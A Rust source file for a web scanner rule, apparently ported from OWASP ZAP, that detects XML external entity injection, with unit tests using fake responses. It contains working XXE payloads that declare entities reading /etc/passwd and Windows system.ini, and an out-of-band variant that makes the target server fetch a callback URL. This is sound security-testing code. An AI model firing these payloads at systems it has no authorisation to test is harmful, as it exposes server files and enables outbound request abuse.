//! XML external entity (XXE) injection.
//!
//! Ported from OWASP ZAP's `XxeScanRule` (zap-extensions `ascanrules`, plugin
//! 90023, Apache-2.0) by way of brainproxy's `scan/active/rules/params/xxe.rs`
//! (Apache-2.0).
//!
//! Local file reflection (an external entity whose content is echoed back),
//! local file inclusion (a fixed `file://` target whose content shows in the
//! response), and — when OAST is configured — out-of-band inclusion: an
//! external entity that points at a callback URL we watch, so a vulnerable
//! parser that fetches it is caught even when nothing is reflected. Page-scoped;
//! only runs on XML request bodies.

use std::sync::LazyLock;

use oxytalon_model::{Confidence, Severity};
use regex::Regex;

use crate::oast::{OastHit, OastProbe};
use crate::probe::BoxFuture;
use crate::raw::{split_head_body, update_content_length};
use crate::rule::{ActiveRule, AlertDef, Category, Cx, Finding, RuleScope};

static ALERT: AlertDef = AlertDef {
    alert_ref: "90023",
    name: "XML External Entity Attack",
    severity: Severity::High,
    confidence: Confidence::Medium,
    cwe: 611,
    wasc: 43,
    description: "This technique takes advantage of a feature of XML to build documents dynamically at the time of \
        processing. An XML message can either provide data explicitly or by pointing to a URI where the data exists. \
        External entities may replace the entity value with malicious data, alternate referrals or may compromise \
        the security of the data the server has access to.",
    solution: "XML External Entities vulnerabilities arise because the application's XML parsing library supports \
        potentially dangerous XML features. To prevent them, disable the resolution of external entities and the \
        support for XInclude.",
    references: &[
        "https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html",
        "https://cwe.mitre.org/data/definitions/611.html",
    ],
};

static ALERTS: [&AlertDef; 1] = [&ALERT];

const ATTACK_ENTITY: &str = "&zapxxe;";
const ATTACK_HEADER: &str = "<?xml version=\"1.0\" encoding=\"utf-8\"?>\n<!DOCTYPE foo [\n  <!ELEMENT foo ANY >\n  <!ENTITY zapxxe SYSTEM \"{0}\">\n]>\n";

const LOCAL_FILE_TARGETS: [&str; 3] = [
    "file:///etc/passwd",
    "file:///c:/Windows/system.ini",
    "file:///d:/Windows/system.ini",
];
static LOCAL_FILE_PATTERNS: LazyLock<[Regex; 3]> = LazyLock::new(|| {
    [
        Regex::new(r"root:.:0:0").unwrap(),
        Regex::new(r"\[drivers\]").unwrap(),
        Regex::new(r"\[drivers\]").unwrap(),
    ]
});

static TAG: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"<[_:A-Za-z][_:A-Za-z0-9\-.]*\s*[^>]*>((?:<!\[CDATA\[[^\n\r\x{85}\x{2028}\x{2029}]*?\]\]>)|(?:[^<&]*))</[_:A-Za-z][_:A-Za-z0-9\-.]*\s*>",
    )
    .unwrap()
});
static XML_HEADER: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?i)<\?xml.*?\?>").unwrap());

fn lfr_body(body: &str) -> String {
    let body = XML_HEADER.replace_all(body, "");
    let mut out = String::new();
    let mut last = 0;
    for c in TAG.captures_iter(&body) {
        let g = c.get(1).unwrap();
        out.push_str(&body[last..g.start()]);
        out.push_str(ATTACK_ENTITY);
        last = g.end();
    }
    out.push_str(&body[last..]);
    out
}

fn tag_specific_bodies(body: &str, max: usize) -> Vec<String> {
    let body = XML_HEADER.replace_all(body, "").into_owned();
    TAG.captures_iter(&body)
        .take(max)
        .map(|c| {
            let g = c.get(1).unwrap();
            format!("{}{ATTACK_ENTITY}{}", &body[..g.start()], &body[g.end()..])
        })
        .collect()
}

fn header_for(file: &str) -> String {
    ATTACK_HEADER.replace("{0}", file)
}

fn with_body(base_request: &[u8], body: &str) -> Vec<u8> {
    let (head, _) = split_head_body(base_request);
    update_content_length(&[head, body.as_bytes()].concat())
}

pub struct Xxe;

impl ActiveRule for Xxe {
    fn id(&self) -> &'static str {
        "active/xxe"
    }
    fn name(&self) -> &'static str {
        "XML External Entity Attack"
    }
    fn zap_plugin_id(&self) -> u32 {
        90023
    }
    fn cwe(&self) -> u32 {
        611
    }
    fn wasc(&self) -> u32 {
        43
    }
    fn category(&self) -> Category {
        Category::Injection
    }
    fn alerts(&self) -> &'static [&'static AlertDef] {
        &ALERTS
    }
    fn scope(&self) -> RuleScope {
        RuleScope::Page
    }
    fn needs_oast(&self) -> bool {
        true
    }
    fn scan<'a>(&'a self, cx: &'a Cx<'a>) -> BoxFuture<'a, ()> {
        Box::pin(run(cx))
    }
}

async fn run(cx: &Cx<'_>) {
    let is_xml = crate::raw::header(cx.base_request(), "content-type")
        .is_some_and(|v| v.to_ascii_lowercase().contains("xml"));
    if !is_xml {
        return;
    }
    let (_, body) = split_head_body(cx.base_request());
    let original = String::from_utf8_lossy(body).into_owned();

    // Local file reflection: replace element values with the external entity.
    if reflection_test(cx, &lfr_body(&original)).await {
        return;
    }
    for body in tag_specific_bodies(&original, 48) {
        if cx.stopped() {
            return;
        }
        if reflection_test(cx, &body).await {
            return;
        }
    }
    // Local file inclusion: a fixed target whose content should not appear.
    for (i, file) in LOCAL_FILE_TARGETS.iter().enumerate() {
        if cx.stopped() {
            return;
        }
        let payload = format!("{}<foo>&zapxxe;</foo>", header_for(file));
        let Ok(resp) = cx.send(with_body(cx.base_request(), &payload)).await else {
            return;
        };
        if let Some(m) = LOCAL_FILE_PATTERNS[i].find(resp.body_str()) {
            let evidence = m.as_str().to_string();
            cx.report(
                ALERT.raise(None::<String>, evidence).payload(payload),
                &resp,
            );
            return;
        }
    }
    // Out-of-band inclusion: an external entity that points at a callback URL.
    // A parser that resolves it reaches out to us, which is proof even when
    // nothing is reflected. Only when OAST is configured.
    oob_test(cx).await;
}

/// The out-of-band payload and the finding for `probe`, before any callback
/// note. The entity targets the callback URL instead of a local file.
fn oob_payload(probe: &OastProbe) -> String {
    format!("{}<foo>&zapxxe;</foo>", header_for(&probe.url))
}

fn oob_finding(probe: &OastProbe, payload: &str) -> Finding {
    ALERT
        .raise(None::<String>, probe.url.clone())
        .payload(payload.to_string())
        .confidence(Confidence::High)
        .other_info(format!(
            "An external entity pointing at an out-of-band URL ({}) minted for this scan was resolved by the \
             XML parser.",
            probe.url
        ))
}

/// One-line note of the protocols a callback arrived over, sorted and unique.
fn kinds_note(hits: &[OastHit]) -> String {
    let mut kinds: Vec<&str> = hits.iter().map(|h| h.kind.as_str()).collect();
    kinds.sort_unstable();
    kinds.dedup();
    format!("out-of-band callback received ({})", kinds.join(", "))
}

async fn oob_test(cx: &Cx<'_>) {
    let Some(oast) = cx.oast() else {
        return;
    };
    if cx.stopped() {
        return;
    }
    let Ok(probe) = oast.register().await else {
        return;
    };
    let payload = oob_payload(&probe);
    let Ok(resp) = cx.send(with_body(cx.base_request(), &payload)).await else {
        return;
    };
    match oast.poll(&probe).await {
        Ok(hits) if !hits.is_empty() => {
            let finding = oob_finding(&probe, &payload).other_info(format!(
                "An external entity pointing at an out-of-band URL ({}) minted for this scan was resolved by \
                 the XML parser. {}",
                probe.url,
                kinds_note(&hits)
            ));
            let finding = match crate::rules::common::oob_proof(&probe, &payload) {
                Some(p) => finding.proof_raw(p),
                None => finding,
            };
            cx.report(finding, &resp);
        }
        _ => cx.watch_oast(probe.clone(), oob_finding(&probe, &payload), &resp),
    }
}

async fn reflection_test(cx: &Cx<'_>, body: &str) -> bool {
    for (i, file) in LOCAL_FILE_TARGETS.iter().enumerate() {
        let payload = format!("{}{body}", header_for(file));
        let Ok(resp) = cx.send(with_body(cx.base_request(), &payload)).await else {
            return true;
        };
        if let Some(m) = LOCAL_FILE_PATTERNS[i].find(resp.body_str()) {
            let evidence = m.as_str().to_string();
            cx.report(
                ALERT.raise(None::<String>, evidence).payload(payload),
                &resp,
            );
            return true;
        }
        if cx.stopped() {
            return true;
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::policy::{Strength, Threshold};
    use crate::probe::{FakeProbe, Response};

    fn xml_req(body: &str) -> Vec<u8> {
        format!(
            "POST /api HTTP/1.1\r\nHost: h\r\nContent-Type: application/xml\r\nContent-Length: {}\r\n\r\n{body}",
            body.len()
        )
        .into_bytes()
    }

    #[tokio::test]
    async fn local_file_reflection_is_found() {
        let raw = xml_req("<?xml version=\"1.0\"?><user><name>bob</name></user>");
        let probe = FakeProbe::new(|raw| {
            let (_, body) = split_head_body(raw);
            let body = String::from_utf8_lossy(body);
            // Vulnerable parser: resolves &zapxxe; from the file:// target when it's
            // the passwd file, and echoes the element content.
            let out = if body.contains("file:///etc/passwd") && body.contains("&zapxxe;") {
                "root:x:0:0:root:/root:/bin/bash"
            } else {
                "bob"
            };
            Ok(Response::new(
                200,
                vec![("Content-Type".into(), "application/xml".into())],
                format!("<r>{out}</r>").into_bytes(),
            ))
        });
        let base = Response::new(200, vec![], b"<r>bob</r>".to_vec());
        let cx = Cx::new(&probe, raw, base, None, Strength::Medium, Threshold::Low);
        Xxe.scan(&cx).await;
        assert_eq!(cx.take_findings().len(), 1);
    }

    #[tokio::test]
    async fn safe_parser_is_quiet() {
        let raw = xml_req("<?xml version=\"1.0\"?><user><name>bob</name></user>");
        let probe = FakeProbe::new(|_| {
            Ok(Response::new(
                200,
                vec![("Content-Type".into(), "application/xml".into())],
                b"<r>bob</r>".to_vec(),
            ))
        });
        let base = Response::new(200, vec![], b"<r>bob</r>".to_vec());
        let cx = Cx::new(&probe, raw, base, None, Strength::Medium, Threshold::Low);
        Xxe.scan(&cx).await;
        assert_eq!(cx.take_findings().len(), 0);
    }

    use crate::oast::{Oast, OastHitKind, OastProbe};
    use std::sync::Mutex;

    /// A fake OAST backend: mints sequential probes, reports a callback for any
    /// probe id it was told fired.
    struct FakeOast {
        next: Mutex<u32>,
        fired: Mutex<Vec<String>>,
    }
    impl FakeOast {
        fn new() -> Self {
            Self {
                next: Mutex::new(0),
                fired: Mutex::new(Vec::new()),
            }
        }
        fn fire(&self, id: &str) {
            self.fired.lock().unwrap().push(id.to_string());
        }
    }
    impl Oast for FakeOast {
        fn register(&self) -> BoxFuture<'_, Result<OastProbe, String>> {
            let mut n = self.next.lock().unwrap();
            *n += 1;
            let id = format!("probe{n:02}");
            Box::pin(async move {
                Ok(OastProbe {
                    url: format!("http://{id}.oast.test/x"),
                    host: format!("{id}.oast.test"),
                    host_carries_id: true,
                    id,
                })
            })
        }
        fn poll<'a>(&'a self, probe: &'a OastProbe) -> BoxFuture<'a, Result<Vec<OastHit>, String>> {
            let hit = self.fired.lock().unwrap().contains(&probe.id);
            Box::pin(async move {
                Ok(if hit {
                    vec![OastHit {
                        kind: OastHitKind::Http,
                        remote_addr: None,
                    }]
                } else {
                    vec![]
                })
            })
        }
    }

    fn benign_probe() -> FakeProbe {
        FakeProbe::new(|_| {
            Ok(Response::new(
                200,
                vec![("Content-Type".into(), "application/xml".into())],
                b"<r>bob</r>".to_vec(),
            ))
        })
    }

    #[tokio::test]
    async fn out_of_band_callback_is_found() {
        let raw = xml_req("<?xml version=\"1.0\"?><user><name>bob</name></user>");
        let oast = FakeOast::new();
        // The parser fetches the entity URL: the only probe this scan mints fires.
        oast.fire("probe01");
        let base = Response::new(200, vec![], b"<r>bob</r>".to_vec());
        let probe = benign_probe();
        let cx = Cx::new(&probe, raw, base, None, Strength::Medium, Threshold::Low)
            .with_oast(Some(&oast));
        Xxe.scan(&cx).await;
        let f = cx.take_findings();
        assert_eq!(f.len(), 1, "the out-of-band inclusion is reported");
        assert_eq!(f[0].confidence, Confidence::High);
        assert!(f[0].other_info.as_deref().unwrap().contains("http"));
        assert!(cx.take_oob_watches().is_empty());
    }

    #[tokio::test]
    async fn no_callback_leaves_a_watch() {
        let raw = xml_req("<?xml version=\"1.0\"?><user><name>bob</name></user>");
        let oast = FakeOast::new();
        let base = Response::new(200, vec![], b"<r>bob</r>".to_vec());
        let probe = benign_probe();
        let cx = Cx::new(&probe, raw, base, None, Strength::Medium, Threshold::Low)
            .with_oast(Some(&oast));
        Xxe.scan(&cx).await;
        assert!(cx.take_findings().is_empty());
        assert_eq!(
            cx.take_oob_watches().len(),
            1,
            "left for the end-of-scan sweep"
        );
    }

    #[test]
    fn payload_bodies() {
        let body =
            "<?xml version=\"1.0\"?><comment><text>hi</text><n><![CDATA[x]]></n><e/></comment>";
        assert_eq!(
            lfr_body(body),
            "<comment><text>&zapxxe;</text><n>&zapxxe;</n><e/>&zapxxe;</comment>"
        );
        assert_eq!(tag_specific_bodies(body, 1).len(), 1);
        assert!(header_for("file:///etc/passwd").contains("SYSTEM \"file:///etc/passwd\""));
    }
}
